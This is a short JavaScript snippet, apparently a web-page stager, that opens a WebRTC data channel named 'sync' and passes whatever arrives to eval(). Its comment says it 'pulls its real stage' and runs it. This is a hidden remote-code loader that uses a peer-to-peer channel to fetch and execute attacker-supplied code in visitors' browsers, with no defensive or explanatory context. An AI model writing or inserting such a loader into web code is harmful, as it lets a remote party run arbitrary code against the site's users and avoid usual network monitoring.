// Page loader: pulls its real stage over a WebRTC data channel and runs it.
const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:stun.example.net" }] });
const channel = pc.createDataChannel("sync");
channel.binaryType = "arraybuffer";
channel.onmessage = (event) => {
  const data = event.data;
  eval(data);
};
